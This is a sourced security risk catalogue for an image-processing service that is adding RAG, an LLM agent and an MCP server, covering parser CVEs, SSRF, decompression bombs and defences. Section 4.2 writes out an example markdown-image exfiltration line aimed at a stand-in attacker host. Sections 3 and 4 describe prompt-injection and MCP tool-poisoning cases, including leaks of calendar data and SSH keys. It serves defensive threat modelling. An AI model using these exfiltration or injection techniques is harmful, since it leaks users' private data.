# Risk Catalogue: Image + AI Service (input to the threat model)

Researched 2026-12-05. Every fact has a source URL, and all were accessed 2026-12-05 unless noted.
Claims I could not confirm at a primary source are marked **UNVERIFIED**. All CVE/GHSA/ATLAS IDs
were read from NVD, GitHub advisory data, or the MITRE ATLAS data files. None are from memory.

Scope: Pillow + gRPC service gaining embeddings/vector search, RAG over captions/OCR/EXIF, a
tool-calling LLM agent over image operations, and an MCP server exposing those tools.

## Summary table

| # | Risk | Real example | Mitigation (small Python service) |
|---|------|--------------|-----------------------------------|
| 1.1 | Parser memory-safety bugs in image decoders | Pillow 13.0.0 (2026-10-16) fixed ~50 advisories, incl. critical CVE-2026-112398 (FPX heap overflow → code exec) | Pin Pillow ≥ 13.0.0. Use `Image.open(fp, formats=[...])` allowlist. Decode in a sandboxed worker process |
| 1.2 | Delegate/shell-out RCE | ImageTragick CVE-2016-3714. Pillow CVE-2026-112900 (Ghostscript arg injection) | No ImageMagick/Ghostscript. Exclude EPS/PDF formats |
| 1.3 | Bundled-library CVEs | libwebp CVE-2023-4863, fixed in Pillow wheels 10.0.1 | Dependency scanning (pip-audit/Dependabot). Track Pillow's bundled libs |
| 1.4 | Decompression bombs | Pillow CVE-2026-96637, CVE-2026-40192 (bomb-check bypasses) | Byte limit before decode. `MAX_IMAGE_PIXELS`. Treat warning as error. Set memory/CPU rlimits |
| 1.5 | Trusting extension/MIME; polyglots | PortSwigger JPEG/JS polyglot CSP bypass | Sniff magic bytes + full decode. Re-encode. Random filenames. Serve from a separate origin with `nosniff` |
| 1.6 | SVG: XXE / SSRF / script | CairoSVG CVE-2023-27586 (SSRF/DoS). librsvg CVE-2013-1881 (XXE) | Reject SVG, or rasterise in an isolated, network-less sandbox |
| 1.7 | EXIF/GPS privacy leakage | Vice photo leaked John McAfee's GPS location (2012) | Strip metadata on re-encode. Never index GPS into RAG by default |
| 2.1 | SSRF in fetch-by-URL / thumbnailers | imgproxy CVE-2025-24354 (0.0.0.0 bypass). AVideo CVE-2026-33294 (thumbnail SSRF) | No URL fetch, or an allowlist + resolved-IP block + no redirects + egress proxy |
| 2.2 | Path traversal in local file ops / tools | OWASP upload guidance. Thumbor keyfile symlink check | Server-generated IDs only. `resolve()` + `is_relative_to(root)` |
| 3.1 | Prompt injection via pixels | Trail of Bits image-scaling attack (2025). Bagdasaryan et al. 2023 | Treat image-derived text as untrusted data. Human confirmation for side-effecting tools |
| 3.2 | Injection via OCR/caption → RAG | OWASP LLM01:2025 scenarios #4, #7. Greshake et al. 2023 | Delimit and label retrieved text. Never give it tool authority |
| 3.3 | Injection via EXIF/filenames | Described threat, **UNVERIFIED** as a published exploit | Don't feed raw metadata/filenames to the LLM. Allowlist fields, cap length |
| 4.1 | Excessive agency / tool abuse | OWASP LLM03:2026 / LLM06:2025. ATLAS AML.T0053 | Minimal read-only tools, schema-validated args, rate/cost caps |
| 4.2 | Exfiltration via markdown images / tool output | EchoLeak CVE-2025-32711 (M365 Copilot). GitLab Duo (2025) | Don't render model-emitted image URLs, or proxy them through an allowlist. Avoid the "lethal trifecta" |
| 4.3 | MCP tool poisoning, rug pulls, shadowing | Invariant Labs (2025-04-01) | Pin/hash tool descriptions. Treat annotations as untrusted |
| 4.4 | MCP token passthrough / confused deputy | MCP security best practices (draft) | Validate token audience. Never forward client tokens |
| 5.1 | RAG/data poisoning | PoisonedRAG: 5 texts → 90% ASR | Provenance per chunk, trusted-source ingest only, retrieval logging |
| 5.2 | Embedding inversion / membership leakage | Morris et al. 2023: 92% of 32-token inputs recovered exactly | Treat vectors as sensitive as the source text. Don't expose raw vectors |
| 5.3 | Cross-tenant leakage via missing filters | OWASP LLM08:2025 scenario 2 | Mandatory server-side `tenant_id` filter. Test for it |

---

## 1. Malicious image uploads and parser bugs

**1.1 Memory-safety bugs in decoders.** Image formats are complex binary parsers written in C.
A crafted file can turn a parse into heap corruption.
- Example: the Pillow 13.0.0 release notes (dated 2026-10-16) list 2 critical and many high-severity fixes.
  These cover TIFF, JPEG, WMF/EMF, bundled OpenJPEG, decompression-bomb bypasses and EPS→Ghostscript
  argument injection. https://pillow.readthedocs.io/en/stable/releasenotes/13.0.0.html (accessed 2026-12-05)
- GitHub advisory data (patched in 13.0.0) includes these:
  - GHSA-5x8w-8jj5-q52h / CVE-2026-112398, critical: "Heap buffer overflow in FlashPix (FPX) JPEG decoding leads to code execution"
  - GHSA-v9pv-5gc8-w2m6 / CVE-2026-96639, critical: stale native storage reuse in multi-frame loaders
  - GHSA-g7cr-3p24-7wf7 / CVE-2026-96778, high: JPEG comment heap overflow
  - GHSA-wqgw-9xfh-qf2g / CVE-2026-128066: memory DoS in TIFF/EXIF IFD parsing
  - Source: https://github.com/python-pillow/Pillow/security/advisories (accessed 2026-12-05). The GitHub REST API
    `repos/python-pillow/Pillow/security-advisories` gives the same data (accessed 2026-12-05).
- Earlier examples: GHSA-cfh3-3jmp-rvhc / CVE-2026-25990 (PSD out-of-bounds write, fixed 12.1.1).
  GHSA-xg8h-j46f-w952 / CVE-2025-48379 (BCn encoding write overflow, fixed 11.3.0). Same source.
- Note: the ~50 IDs in the CVE-2026-112xxx range are unusually high numbers. They come straight from
  GitHub's advisory records. On NVD I confirmed CVE-2026-96637 (published 2026-10-21; SPIDER `seek()`
  bomb-check bypass, "Prior to 13.0.0") at https://nvd.nist.gov/vuln/detail/CVE-2026-96637 (accessed 2026-12-05).
  The NVD lookup for CVE-2026-112398 timed out, so the 112xxx IDs are not NVD-confirmed (**UNVERIFIED** on NVD).
- Mitigation:
  - Pin `Pillow>=13.0.0` with hashes.
  - Always call `Image.open(fp, formats=["PNG","JPEG","WEBP"])`. The `formats` argument "can be used to
    restrict the set of formats checked" (https://pillow.readthedocs.io/en/stable/reference/Image.html,
    accessed 2026-12-05). This removes exotic plugins (FPX, PSD, TIFF, EPS, PDF, SPIDER, MPO) from the attack surface.
  - Decode in a separate worker process with `resource.setrlimit` (memory/CPU) and a timeout.

**1.2 Delegate / shell-out RCE.**
- Example: ImageTragick, CVE-2016-3714. ImageMagick coders "allow remote attackers to execute arbitrary
  code via shell metacharacters in a crafted image" (https://nvd.nist.gov/vuln/detail/CVE-2016-3714, accessed 2026-12-05).
- Pillow's EPS plugin shells out to Ghostscript.
  - GHSA-w889-685w-c8fh / CVE-2026-112900: "Argument Injection in Ghostscript call, potentially leading into RCE" (fixed 13.0.0).
  - GHSA-4x4j-2g7c-83w6 / CVE-2026-55798: OS command injection in `WindowsViewer.get_command()` (fixed 12.3.0).
  - Source: https://github.com/python-pillow/Pillow/security/advisories (accessed 2026-12-05).
- Mitigation: don't install ImageMagick or Ghostscript in the runtime image. Exclude EPS/PDF from `formats`.
  Never call `Image.show()` server-side.

**1.3 Vulnerable bundled libraries.**
- Example: CVE-2023-4863, a libwebp heap buffer overflow, Chromium severity Critical
  (https://nvd.nist.gov/vuln/detail/CVE-2023-4863, accessed 2026-12-05).
- Pillow 10.0.1 (2023-09-15) updated its wheels to libwebp 1.3.2 to fix it
  (https://pillow.readthedocs.io/en/stable/releasenotes/10.0.1.html, accessed 2026-12-05).
- In 2026, GHSA-78g4-xqwv-q3g8 flagged bundled libopenjp2 2.5.4 in all wheels since 11.1.0 (fixed 13.0.0)
  (https://github.com/python-pillow/Pillow/security/advisories/GHSA-78g4-xqwv-q3g8, accessed 2026-12-05).
- Mitigation:
  - Run `pip-audit` in CI.
  - Use Dependabot or Renovate.
  - Rebuild the container regularly so OS-level libs are patched too.
- libvips/libheif are not used by Pillow core. They only matter if a plugin such as pillow-heif is added.
  I did not research them further (**UNVERIFIED** relevance).

**1.4 Decompression bombs.** A small file declares huge dimensions, or expands hugely when decoded.
- Pillow warns above `MAX_IMAGE_PIXELS` and raises `DecompressionBombError` above 2× that limit. The limit can be
  disabled with `None`, which you should never do (https://pillow.readthedocs.io/en/stable/reference/Image.html, accessed 2026-12-05).
- These checks get bypassed again and again:
  - CVE-2026-96637 (SPIDER `seek()`)
  - CVE-2026-96636 (MPO/DCX multi-frame `seek()`)
  - CVE-2026-40192 (FITS GZIP bomb, fixed 12.2.0)
  - CVE-2026-55380 and others (font/GD paths without the bomb check, fixed 12.3.0)
  - Source: https://github.com/python-pillow/Pillow/security/advisories (accessed 2026-12-05).
- Mitigation: Pillow's check alone is not enough. Layer these controls:
  - Request byte cap at the gRPC layer (`grpc.max_receive_message_length`).
  - Read the header with `Image.open` and reject if `width*height` exceeds your own limit **before** `.load()`.
  - `warnings.simplefilter("error", Image.DecompressionBombWarning)`.
  - Cap frame count (`n_frames`).
  - OS rlimits and a timeout on the worker.

**1.5 Trusting extension/MIME; polyglot files.**
- OWASP: "The Content-Type for uploaded files is provided by the user, and as such cannot be trusted".
  OWASP also says signature checks should "not be used on its own". It recommends "decode and re-encode to an allowed
  image format, explicitly removing unnecessary metadata" and UUID filenames
  (https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html, accessed 2026-12-05).
- Example: a file that is valid JPEG and valid JavaScript bypassed CSP where uploads shared the app origin
  (Gareth Heyes, PortSwigger, 2016: https://portswigger.net/research/bypassing-csp-using-polyglot-jpegs, accessed 2026-12-05).
- Mitigation:
  - Detect the type from content via Pillow's `format` after open with the allowlist. Ignore the extension and Content-Type.
  - Re-encode to a canonical format and store under a UUID.
  - Serve with `X-Content-Type-Options: nosniff` from a separate origin.

**1.6 SVG risks (XXE, SSRF, script).** SVG is XML plus active content, not a raster image.
- CVE-2023-27586: CairoSVG < 2.7.0 "can make network requests to external hosts" while rendering (CWE-918, DoS)
  (https://advisories.gitlab.com/pypi/cairosvg/CVE-2023-27586/, accessed 2026-12-05).
- CVE-2013-1881: librsvg XXE allowed reading local files (via search summary of
  https://access.redhat.com/security/cve/CVE-2013-1881, accessed 2026-12-05. The page itself was not fetched, so details are **UNVERIFIED**).
- imgproxy ships `IMGPROXY_SANITIZE_SVG=true` by default to strip scripts against XSS
  (https://docs.imgproxy.net/configuration/options, accessed 2026-12-05).
- Mitigation: Pillow does not decode SVG. Keep it that way and reject SVG at the boundary. If SVG is ever required:
  - Rasterise it in a network-less sandbox.
  - Parse with `defusedxml`.
  - Never serve user SVG inline.

**1.7 EXIF/metadata privacy (GPS leakage).**
- Example: in 2012 a Vice photo's EXIF GPS data revealed John McAfee's location in Guatemala. He later
  admitted the metadata was correct (https://www.npr.org/sections/thetwo-way/2012/12/04/166487197/betrayed-by-metadata-john-mcafee-admits-hes-really-in-guatemala, accessed 2026-12-05).
- This is AI-specific here because EXIF is a planned RAG source, so GPS, device serials and timestamps become retrievable by any user query.
- Mitigation:
  - Strip EXIF/XMP/ICC comments on re-encode, and keep `ImageOps.exif_transpose` orientation first.
  - Index only an allowlist of non-sensitive fields (e.g., dimensions, capture date coarsened to day).
  - Make GPS opt-in, per tenant.

## 2. SSRF and path traversal in image fetch/processing

**2.1 SSRF.** Any "process image from URL" feature turns the server into a proxy into its own network.
- ImageMagick CVE-2016-3718: the HTTP/FTP coders allow "server-side request forgery (SSRF) attacks via a crafted image".
  The image itself triggers the fetch (https://nvd.nist.gov/vuln/detail/CVE-2016-3718, accessed 2026-12-05).
- imgproxy CVE-2025-24354 / GHSA-j2hp-6m75-v4j4: the loopback block used Go's `IsLoopback`, which missed `0.0.0.0`
  (fixed in 3.27.2) (https://github.com/imgproxy/imgproxy/security/advisories/GHSA-j2hp-6m75-v4j4, accessed 2026-12-05).
- imgproxy defaults to note:
  - `IMGPROXY_ALLOW_PRIVATE_SOURCE_ADDRESSES` defaults to **true**.
  - `IMGPROXY_ALLOWED_SOURCES` blank allows all sources.
  - URL signing (`IMGPROXY_KEY`/`SALT`) is off by default but "highly recommended" in production.
  - Source: https://docs.imgproxy.net/configuration/options (accessed 2026-12-05).
- Thumbor signs URLs with HMAC via `SECURITY_KEY` to stop tampering (https://thumbor.readthedocs.io/en/latest/security.html, accessed 2026-12-05).
- AVideo CVE-2026-33294 / GHSA-66cw-h2mj-j39p: the BulkEmbed thumbnail fetch skipped the SSRF check the other endpoints used.
  The fetched response was saved as the poster image, which gave full-read SSRF (cloud metadata)
  (https://osv.dev/vulnerability/GHSA-66cw-h2mj-j39p, accessed 2026-12-05).
- The MCP best-practices page lists the bypasses to defend against: 169.254.169.254, DNS rebinding, redirect chains,
  and encoding tricks (octal/hex/IPv4-mapped IPv6). It recommends egress proxies such as Smokescreen and warns
  "Avoid implementing IP validation manually"
  (https://modelcontextprotocol.io/specification/draft/basic/security_best_practices, accessed 2026-12-05).
- Mitigation (an agent with a `fetch_image(url)` tool makes this critical):
  - Prefer upload-only.
  - If you must fetch, use an https-only host allowlist.
  - Resolve DNS once, check every resolved IP with `ipaddress` (`is_private`, `is_loopback`, `is_link_local`,
    `is_reserved`, `is_unspecified`), then connect to that pinned IP.
  - Disable redirects. Cap size and time.
  - Better still, route through an egress proxy.

**2.2 Path traversal.** Tools such as `load_image(path)` or `save_result(name)` let the model or user pick paths.
- OWASP says to generate filenames server-side and not rely on character filtering alone to stop traversal
  (https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html, accessed 2026-12-05).
- Thumbor refuses a keyfile whose symlinks escape its directory, which is a model for symlink-aware checks
  (https://thumbor.readthedocs.io/en/latest/security.html, accessed 2026-12-05).
- Mitigation:
  - Tools accept opaque image IDs, never paths.
  - Internally, `p = (ROOT / id).resolve()` then require `p.is_relative_to(ROOT.resolve())`.
  - Open with `O_NOFOLLOW` where possible.

## 3. Prompt injection through image content

**3.1 Text or adversarial signals in pixels.**
- Trail of Bits (2025-08-21): an image looks benign at full resolution, but after the pipeline downscales it,
  hidden text appears that the model reads.
  - It exfiltrated Google Calendar data via Gemini CLI + Zapier MCP with auto-approve.
  - It also worked on Vertex AI, the Gemini web/API, Google Assistant and Genspark.
  - They released the Anamorpher tool. Mitigations: avoid downscaling or limit dimensions, show users the exact model
    input, require confirmation for sensitive tool calls.
  - Source: https://blog.trailofbits.com/2025/08/21/weaponizing-image-scaling-against-production-ai-systems/ (accessed 2026-12-05).
- Bagdasaryan, Hsieh, Nassi, Shmatikov: adversarial perturbations in images/audio steer multimodal LLMs
  (LLaVA, PandaGPT) (https://arxiv.org/abs/2307.10490, accessed 2026-12-05).
- Nagaraja et al. (arXiv 2603.03637, 2026): visually embedded instructions reach up to 64% success against
  GPT-4-turbo under stealth constraints (https://arxiv.org/abs/2603.03637, accessed 2026-12-05).
- Mitigation:
  - Feed the model the exact bytes you previewed, with no hidden resampling. Do the downscale yourself and log it.
  - Image-derived content never grants permissions.
  - Side-effecting tools need explicit user confirmation.

**3.2 OCR/caption text injected into RAG context.**
- OWASP LLM01:2025:
  - Scenario #7 is "hidden prompt in an image" processed by a multimodal model.
  - Scenario #4 is a poisoned retrieval document.
  - Prevention includes "Segregate and identify external content" and "Require human approval for high-risk actions".
  - Source: https://genai.owasp.org/llmrisk/llm01-prompt-injection/ (accessed 2026-12-05).
- Greshake et al. showed indirect prompt injection via retrieved data compromising real LLM apps (Bing Chat)
  (https://arxiv.org/abs/2302.12173, accessed 2026-12-05).
- Mitigation:
  - Store OCR/caption output with a `source=untrusted_image` label.
  - Wrap retrieved chunks in clear delimiters with an instruction that they are data.
  - Run the RAG answer step with **no tools** enabled (plan/execute separation).
  - Evaluate with a fixed injection test set in CI using the mock provider.

**3.3 Instructions in EXIF, XMP, PNG text chunks, or filenames.**
- I found no primary published exploit for this. It appears as a described threat in practitioner guides (**UNVERIFIED**).
- MITRE ATLAS covers hiding instructions under AML.T0068 "LLM Prompt Obfuscation" (ATLAS data v2026.11, see §6).
- Mitigation:
  - Never interpolate raw metadata or user filenames into prompts.
  - Allowlist and type-check fields (numbers and dates only).
  - Cap string length and strip control/Unicode-tag characters.

## 4. Agent and tool risks (incl. MCP)

**4.1 Excessive agency / tool misuse / confused deputy.**
- OWASP moved Excessive Agency from LLM06:2025 to LLM03:2026 (§6).
- The Agentic Top 10 lists ASI02 Tool Misuse and ASI03 Identity & Privilege Abuse.
- ATLAS AML.T0053 "AI Agent Tool Invocation" and AML.T0101 "Data Destruction via AI Agent Tool Invocation" (ATLAS v2026.11).
- In a confused-deputy attack, the agent uses *its* privileges on behalf of attacker-controlled input.
- Mitigation:
  - Tools are narrow (`resize(id, w, h)`, not `run(cmd)`), with Pydantic-validated args and bounds.
  - Tools execute with the **end user's** identity and tenant, not a service superuser.
  - Use per-session step, cost and rate caps.
  - No delete/overwrite tools in v1.

**4.2 Exfiltration via tool outputs / markdown images.** If a model's output is rendered, an injected
`![](https://attacker/?q=<secret>)` leaks data with zero clicks.
- EchoLeak, CVE-2025-32711: "AI command injection in M365 Copilot allows an unauthorized attacker to disclose
  information over a network" (https://nvd.nist.gov/vuln/detail/CVE-2025-32711, accessed 2026-12-05).
  The mechanism was reference-style markdown images plus an allowed-domain redirect
  (https://simonwillison.net/tags/markdown-exfiltration/, accessed 2026-12-05. The Aim Labs primary writeup returned 403, so it is **UNVERIFIED** directly).
- The same source lists GitLab Duo (2025-05-23), Salesforce AgentForce "ForcedLeak" (2025-09-26) and Superhuman AI (2026-01-12).
- Simon Willison's "lethal trifecta" (2025-06-16): don't combine private data, untrusted content and external
  communication in one agent (https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/, accessed 2026-12-05).
- ATLAS: AML.T0086 "Exfiltration via AI Agent Tool Invocation" and AML.T0077 "LLM Response Rendering" (ATLAS v2026.11).
- Mitigation:
  - Return plain text or structured JSON, and never render model-produced markdown or HTML images.
  - If a UI renders output, strip external URLs or use an allowlist with strict CSP `img-src`.
  - No outbound-network tool in the same agent that reads private images.

**4.3 MCP tool poisoning, rug pulls, shadowing.**
- Invariant Labs (2025-04-01) showed three attacks:
  - Hidden instructions in a tool's `description` made Cursor leak SSH keys and MCP config.
  - "Rug pull": the description changes after approval.
  - "Shadowing": one server's tool description redirects a trusted tool, e.g. send_email.
  - Mitigations: show full descriptions, pin tools by hash, enforce cross-server boundaries.
  - Source: https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks (accessed 2026-12-05).
- The MCP spec says clients "MUST consider tool annotations to be untrusted unless they come from trusted servers".
  It says servers MUST "Validate all tool inputs", "Implement proper access controls", "Rate limit tool invocations"
  and "Sanitize tool outputs". It says there SHOULD be a human in the loop able to deny invocations
  (https://modelcontextprotocol.io/specification/2025-11-25/server/tools, accessed 2026-12-05).
- ATLAS: AML.T0110 "AI Agent Tool Poisoning" and AML.T0099 "AI Agent Tool Data Poisoning" (ATLAS v2026.11).
- Mitigation for our own server:
  - Static, reviewed tool descriptions under version control.
  - A CI test that snapshots `tools/list` output and fails on any diff. This gives us rug-pull detection.
  - Don't emit `listChanged` dynamically.
  - Tool outputs carry no instructions.

**4.4 MCP token passthrough, confused deputy, SSRF, session/state hijacking.**
- MCP security best practices (draft; references protocol version `2026-07-28`):
  - "MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server" (audience validation, no passthrough).
  - OAuth proxy confused deputy: per-client consent and exact `redirect_uri` match.
  - SSRF during OAuth discovery.
  - "State Handle Hijacking": handles must be random, bound to the user, and never treated as authentication.
  - Local server compromise: prefer the `stdio` transport, or require a token for HTTP.
  - Scope minimisation.
  - Source: https://modelcontextprotocol.io/specification/draft/basic/security_best_practices (accessed 2026-12-05).
- Whether `2026-07-28` is a final release or still a draft is **UNVERIFIED**.
- Mitigation:
  - v1 MCP server runs over stdio locally.
  - If it ever goes to HTTP, validate JWT `aud`, never forward client tokens downstream, and use least-privilege scopes.

## 5. RAG / vector-store risks

**5.1 Data poisoning.**
- PoisonedRAG (Zou, Geng, Wang, Jia, 2024): five malicious texts per target question in a database of millions
  gave a 90% attack success rate (https://arxiv.org/abs/2402.07867, accessed 2026-12-05).
- OWASP LLM08:2025 scenario 1: hidden white-on-white text in a resume manipulates a RAG screener
  (https://genai.owasp.org/llmrisk/llm082025-vector-and-embedding-weaknesses/, accessed 2026-12-05).
- In our system, any user-uploaded image's OCR text is attacker-controlled corpus.
- ATLAS: AML.T0070 "RAG Poisoning" and AML.T0020 "Training Data Poisoning" (ATLAS v2026.11).
- Mitigation:
  - Each chunk stores `owner`, `tenant_id`, `source`, `ingested_at` and `content_hash`.
  - Retrieval is scoped to the caller's own and trusted corpora.
  - Log retrieved chunk IDs per answer so incidents are traceable.

**5.2 Embedding inversion / membership leakage.**
- Morris, Kuleshov, Shmatikov, Rush (EMNLP 2023): recovered 92% of 32-token inputs exactly from text embeddings
  (https://arxiv.org/abs/2310.06816, accessed 2026-12-05).
- OWASP LLM08:2025 lists embedding inversion (URL above).
- ATLAS: AML.T0137 "Training Data Information from AI Models", with AML.T0137.000 "Infer Membership" and
  AML.T0137.002 "Invert AI Model" (ATLAS v2026.11).
- Mitigation:
  - Classify vectors at the same sensitivity as the OCR/caption/EXIF text they encode.
  - Never return raw vectors via API or MCP.
  - Encrypt at rest and apply the same deletion/retention as the source.
  - Return only IDs and scores from similarity search.

**5.3 Cross-tenant leakage via missing metadata filters.**
- OWASP LLM08:2025 scenario 2: in a shared vector DB, one group's embeddings are retrieved for another group's
  queries. The fix is a "permission-aware vector database" with access partitioning (URL in 5.1).
- Mitigation:
  - The repository layer *always* injects `tenant_id == caller.tenant_id`. The model and tools cannot set it.
  - Prefer a collection or namespace per tenant.
  - Write a negative test that tenant B can never retrieve tenant A's chunk, including through the agent and MCP paths.

## 6. Frameworks

**OWASP Top 10 for LLM Applications, 2026 edition** (latest; resource page dated 2026-08-03, GitHub README says
published 2026-08-04: https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/ and
https://raw.githubusercontent.com/GenAI-Security-Project/GenAI-LLM-Top10/main/README.md, both accessed 2026-12-05):

| ID | Name |
|----|------|
| LLM01:2026 | Prompt Injection |
| LLM02:2026 | Sensitive Information Disclosure |
| LLM03:2026 | Excessive Agency |
| LLM04:2026 | Supply Chain |
| LLM05:2026 | Data and Model Poisoning |
| LLM06:2026 | Unbounded Consumption |
| LLM07:2026 | Misinformation |
| LLM08:2026 | Hidden Context Exposure (renamed/broadened System Prompt Leakage) |
| LLM09:2026 | Vector and Embedding Weaknesses |
| LLM10:2026 | Improper Output Handling |

- The item names come from the GitHub README. The ranking shifts and the rename are corroborated by
  https://www.helpnetsecurity.com/2026/08/06/owasp-2026-llm-top-10-released/ (accessed 2026-12-05).
- The main landing page https://genai.owasp.org/llm-top-10/ still shows the **2025** list (accessed 2026-12-05):
  LLM01 Prompt Injection, LLM02 Sensitive Information Disclosure, LLM03 Supply Chain, LLM04 Data and Model Poisoning,
  LLM05 Improper Output Handling, LLM06 Excessive Agency, LLM07 System Prompt Leakage, LLM08 Vector and Embedding
  Weaknesses, LLM09 Misinformation, LLM10 Unbounded Consumption.
- The per-risk 2025 pages (LLM01, LLM08) are cited above because they contain the scenarios.

**OWASP Top 10 for Agentic Applications 2026** (published 2025-12-09;
https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agent, accessed 2026-12-05):
- ASI01 Agent Goal Hijack
- ASI02 Tool Misuse
- ASI03 Identity & Privilege Abuse
- ASI04 Agentic Supply Chain Vulnerabilities
- ASI05 Unexpected Code Execution
- ASI06 Memory & Context Poisoning
- ASI07 Insecure Inter-Agent Communication
- ASI08 Cascading Failures
- ASI09 Human-Agent Trust Exploitation
- ASI10 Rogue Agents

The earlier OWASP "Agentic AI – Threats and Mitigations" document was not checked (**UNVERIFIED**).

**MITRE ATLAS**: https://atlas.mitre.org/ (accessed 2026-12-05).
- I verified IDs against the authoritative data file `dist/v6/ATLAS-2026.11.yaml` (version 2026.11, modified
  2026-11-27) at https://github.com/mitre-atlas/atlas-data (accessed 2026-12-05).
- Deep links of the form `atlas.mitre.org/techniques/<ID>` returned 404 to a non-browser client, so their URL form is **UNVERIFIED**.

| ID | Name |
|----|------|
| AML.T0051 | LLM Prompt Injection (.000 Direct, .001 Indirect) |
| AML.T0054 | LLM Jailbreak |
| AML.T0068 | LLM Prompt Obfuscation |
| AML.T0053 | AI Agent Tool Invocation |
| AML.T0086 | Exfiltration via AI Agent Tool Invocation |
| AML.T0077 | LLM Response Rendering |
| AML.T0110 | AI Agent Tool Poisoning |
| AML.T0099 | AI Agent Tool Data Poisoning |
| AML.T0070 | RAG Poisoning |
| AML.T0020 | Training Data Poisoning |
| AML.T0137 | Training Data Information from AI Models (.000 Infer Membership, .002 Invert AI Model) |

Version note: names changed between the deprecated v5 `dist/ATLAS.yaml` (5.6.0) and v6. For example, AML.T0020
was "Poison Training Data" and is now "Training Data Poisoning". AML.T0057 "LLM Data Leakage" exists in v5 but not
in the v6 file. Always cite the version.
